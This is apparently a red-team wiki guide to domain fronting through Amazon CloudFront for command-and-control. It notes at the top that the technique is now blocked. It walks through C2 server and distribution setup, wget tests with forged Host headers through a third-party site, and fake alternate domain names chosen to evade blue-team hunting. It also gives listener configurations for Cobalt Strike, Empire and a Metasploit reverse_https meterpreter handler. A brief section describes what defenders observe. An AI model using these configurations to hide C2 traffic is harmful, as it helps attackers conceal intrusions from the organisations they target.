# Domain Fronting via CloudFront

Domain fronting via CloudFront is effectively dead and doesn't work anymore:

<https://aws.amazon.com/blogs/networking-and-content-delivery/continually-enhancing-domain-security-on-amazon-cloudfront/>

- [Identifying Frontable Domains](#DomainFrontingviaCloudFront-IdentifyingFrontableDomains)
- [C2 Server Setup](#DomainFrontingviaCloudFront-C2ServerSetup)
- [Distribution Setup](#DomainFrontingviaCloudFront-DistributionSetup)
- [Testing](#DomainFrontingviaCloudFront-Testing)
- [Alternative Names](#DomainFrontingviaCloudFront-AlternativeNames)
- [What Does This Look To Defenders?](#DomainFrontingviaCloudFront-WhatDoesThisLookToDefenders?)
- [Basic Fronting - CloudFront host header](#DomainFrontingviaCloudFront-BasicFronting-CloudFronthostheader)
- [Alternative Name - Fronting with arbitrary host](#DomainFrontingviaCloudFront-AlternativeName-Frontingwitharbitraryhost)
- [Logging](#DomainFrontingviaCloudFront-Logging)
- [Cobalt Strike Listener Setup](#DomainFrontingviaCloudFront-CobaltStrikeListenerSetup)
- [Empire Listener Setup](#DomainFrontingviaCloudFront-EmpireListenerSetup)
- [Metasploit Listener Setup](#DomainFrontingviaCloudFront-MetasploitListenerSetup)

# Identifying Frontable Domains

Domains frontable via CloudFront have a CNAME DNS record that points to \*.[cloudfront.net](http://cloudfront.net) (e.g. [d2i8xsjksabcde.cloudfront.net](http://d2i8xsjksabcde.cloudfront.net)).

- <https://github.com/vysec/DomainFrontingLists/blob/master/Cloudfront.txt>
- <https://github.com/vysec/DomainFrontingLists/blob/master/CloudFront-SSL.txt>
- <https://github.com/vysec/DomainFrontingLists/blob/master/CloudFront-total.txt>
- <https://censys.io/certificates?q=parsed.names:%20cloudfront.net>

# C2 Server Setup

1. Launch a Linux system
2. Register a domain and point the domain's A record to the c2 server IP address, e.g. yourc2domain.com
3. Install a web server sudo apt install nginx
4. Create some test content  sudo echo lulz > /etc/www/html/test.txt
5. Create a SSL certificate and deploy it so you can implement HTTPS from CloudFront to your server. This should be a valid certificate where possible but you can also configure CloudFront to not perform certificate validation.

# Distribution Setup

1. Login to AWS
2. Go to the CloudFront Management Console
3. Select "Create Distribution"
4. "Web" as the distribution method
5. Enter the domain name for your c2 server (yourc2domain.com) in "Origin Domain Name"
6. Set "Origin Protocol Policy" to "Match Viewer"

   ![](3c7d76c1ce6413a2c950ce17b504c4607cad156cab06c8fa243e4189af5ab682)
7. Cobalt Strike/Empire/Metasploit - Set "Allowed HTTP Methods" to "GET, HEAD, OPTIONS, PUT, POST, PATCH, DELETE"
8. Metasploit - Set "Cache Based on Selected Request Headers" to "All" (Also try enabling this option if you have issues with caching on Cobalt Strike/Empire)
9. Cobalt Strike/Empire/Metasploit - Set "Forward Cookies" to "All"
10. Cobalt Strike/Empire/Metasploit - Set "Query String Forwarding and Caching" to "All"

    ![](f68a2aba1b7f5eed85f5c75149992ee4f44fc2772b77e4e1194b5f45bbda016a)
11. Take note of the value in "Domain Name" field in the CloudFront Distrubitons list e.g. d2i8xsjksabcde.cloudfront.net

# Testing

1. Check that you can access the test file directly from your c2 server:

   ```
   wget -O - http://yourc2domain.com/test.txt
   ```
2. Check that you can access the test file via the CloudFront domain namewget -O - http://d2i8xsjksabcde.cloudfront.net/test.txt  
   wget -O - https://d2i8xsjksabcde.cloudfront.net/test.txt
3. Check that you can access the test file via domain fronting through another domain fronted by CloudFront

   ```
   wget -O - http://dwightwilson.smugmug.com/test.txt --header "Host: d2i8xsjksabcde.cloudfront.net"   
   wget -O - https://dwightwilson.smugmug.com/test.txt --header "Host: d2i8xsjksabcde.cloudfront.net" 
   ```

# Alternative Names

Blue teams can hunt for host headers with <blah>.[cloudfront.net](http://cloudfront.net) to try spot domain fronting.

To make their life more difficult you can set any arbitrary alternative name (e.g. lulz.ru) for your distribution (as long as it's not already hosted on CloudFront). There is no validation that you actually own the domain, this behaviour is by design and how CloudFront works.

1. Edit your distribution settings
2. Add any domain to the "Alternate Domain Names (CNAMEs)" field

   ![](c97d8626dac7dac6d86eac9b3db1d7f7dd408968073ca7a16dd4f3cf33f83f44)
3. Check that you can access the test file with the alternative name in the host header

    wget -O - <http://dwightwilson.smugmug.com/test.txt> --header "Host: [lulz.ru](http://lulz.ru)"

    wget -O - <https://dwightwilson.smugmug.com/test.txt> --header "Host: [lulz.ru](http://lulz.ru)"

# What Does This Look To Defenders?

1. A DNS request is performed for the domain you are fronting through (e.g. dwightwilson.smugmug.com) then a HTTP/HTTPS request is sent as below

2. If using HTTPS a client hello is sent for the domain you are fronting through (e.g. dwightwilson.smugmug.com) and a SSL session is established

3. HTTP requests are sent as below (if using HTTPS then encapsulated in SSL and not visible unless SSL inspection is being performed)

# Basic Fronting - CloudFront host header

```
GET /test.txt HTTP/1.1
User-Agent: Wget/1.17.1 (linux-gnu)
Accept: */*
Accept-Encoding: identity
Host: d2i8xsjksabcde.cloudfront.net
Connection: Keep-Alive
```

# Alternative Name - Fronting with arbitrary host

```
GET /test.txt HTTP/1.1
User-Agent: Wget/1.17.1 (linux-gnu)
Accept: */*
Accept-Encoding: identity
Host: lulz.ru
Connection: Keep-Alive
```

# Logging

CloudFront will send the real client IP address in a X-Forwarded-For header. To correctly log this you can either:

1. Configure your web server to log the X-Forwarded-For header
2. Configure your web server to swap the IP address for the actual IP address prior to logging, nginx example:

   ```
    # Warning this trusts X-Forwarded-For headers from the entire Internet
    set_real_ip_from 0.0.0.0/0;
    real_ip_header X-Forwarded-For;
   ```

# Cobalt Strike Listener Setup

Note that Cobalt Strike currently cannot stage via domain fronting. So while the C2 traffic will go via domain fronting you need a reachable HTTP/HTTPS address for staging.

1. Modify your Malleable C2 profile to add the host header needed for both the http-get and http-post directives to redirect traffic to your C2 environment (e.g. d2i8xsjksabcde.cloudfront.net or lulz.ru)

   ```
   http-get {
       ...other stuff...
       client {
              ...other stuff...
              header "Host" "d2i8xsjksabcde.cloudfront.net";
              ...other stuff...
       }
    ...other stuff...
    }  
     
    http-post {
       ...other stuff...
       client {
              ...other stuff...
              header "Host" "d2i8xsjksabcde.cloudfront.net";
              ...other stuff...
       }
    ...other stuff...
    }
   ```
2. Create a reverse\_http or reverse\_https listener with the Host and Port settings set to a domain that points to your team server WITHOUT domain fronting (e.g. your \*.cloudfront.net or a normal HTTP/HTTPS redirecter).
3. Click Save
4. Enter the domains you want to domain front through as a comma separated list in popup window (Cobalt Strike will randomly use all the domains you specify)

# Empire Listener Setup

This assumes you want to use a reverse proxy in front of your listener. You can listen directly on HTTP/HTTPS with Empire if you want but this is not recommended for opsec reasons.

1. Install Empire
2. Configure a listener with the following settings:
   1. Add the required host header to the DefaultProfile (e.g. "|Host:d2i8xsjksabcde.cloudfront.net" or "|Host:lulz.ru")
   2. Set the Host value to the domain you are fronting through (e.g. https://dwightwilson.smugmug.com:443)
   3. Configure the listener to listen locally on a loopback IP address
   4. Take note of the URLs used in the DefaultProfile ]
3. Configure your web server to proxy the URLs through to the listener, example nginx config:

   ```
   location /home/index.php {
       proxy_pass http://127.0.0.1:33333;
   }
   location /view.php {
       proxy_pass http://127.0.0.1:33333;
   }
   location /contact.php {
       proxy_pass http://127.0.0.1:33333;
   }
   ```

![](3fd922fa98e7d6dfc11123287313357fefc47ac9571e95205b7c406d417d6cb8)

# Metasploit Listener Setup

1. Install Metasploit
2. Configure a HTTPS handler with the following settings:
   1. Set LHOST to the domain you are fronting through (e.g. dwightwilson.smugmug.com)
   2. Add the required HTTP host header via HttpHostHeader (e.g. "|Host:d2i8xsjksabcde.cloudfront.net" or "|Host:[lulz.ru](http://lulz.ru)")
   3. Configure a valid certificate via HandlerSSLCert if necessary (i.e. if you are not running a reverse proxy in front on Metasploit that is handling SSL)
   4. Set OverrideRequestHost to true to make Metasploit use the fronted domain for staged requests (if you do not set this then Metasploit will stage directly via the host specified in HttpHostHeader)

Example handler setup:

```
use multi/handler
set payload windows/meterpreter/reverse_https
set LHOST dwightwilson.smugmug.com
set LPORT 443
set HttpHostHeader d2i8xsjksabcde.cloudfront.net
set HandlerSSLCert /home/bobsomnia/cert.pem
set OverrideRequestHost true
```